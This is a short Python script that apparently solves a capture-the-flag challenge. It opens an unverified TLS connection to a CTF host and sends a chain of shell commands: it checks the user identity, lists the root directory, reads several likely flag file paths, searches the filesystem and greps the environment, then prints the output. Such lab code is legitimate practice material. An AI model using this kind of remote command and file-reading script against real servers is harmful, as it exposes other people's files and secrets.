#!/usr/bin/env python3
# -*- coding: utf-8 -*-
import socket, ssl, time, sys

HOST = "qf6wdyhfsb6efytgzc4qddfmu4.env.ctf2.wetolink.com"
IP = "117.21.200.176"
PORT = 9997

ctx = ssl.create_default_context()
ctx.check_hostname = False
ctx.verify_mode = ssl.CERT_NONE

s = socket.create_connection((IP, PORT), timeout=15)
tls = ctx.wrap_socket(s, server_hostname=HOST)
tls.settimeout(2)
print("[*] connected", flush=True)

cmds = (
    "id; pwd; ls -la /; "
    "echo ===FLAG===; "
    "cat /flag 2>/dev/null; cat flag 2>/dev/null; "
    "cat /home/ctf/flag 2>/dev/null; cat /home/*/flag 2>/dev/null; "
    "cat /root/flag 2>/dev/null; "
    "echo ===FIND===; "
    "find / -maxdepth 3 -iname '*flag*' 2>/dev/null; "
    "echo ===ENV===; env 2>/dev/null | grep -i flag; "
    "echo ===END===\n"
)
tls.sendall(cmds.encode())

buf = b""
t_end = time.time() + 8
while time.time() < t_end:
    try:
        d = tls.recv(4096)
        if not d:
            break
        buf += d
        if b"===END===" in buf:
            break
    except socket.timeout:
        pass
    except Exception as e:
        print("[!] recv err:", e, flush=True)
        break

print(buf.decode("utf-8", "replace"))
tls.close()
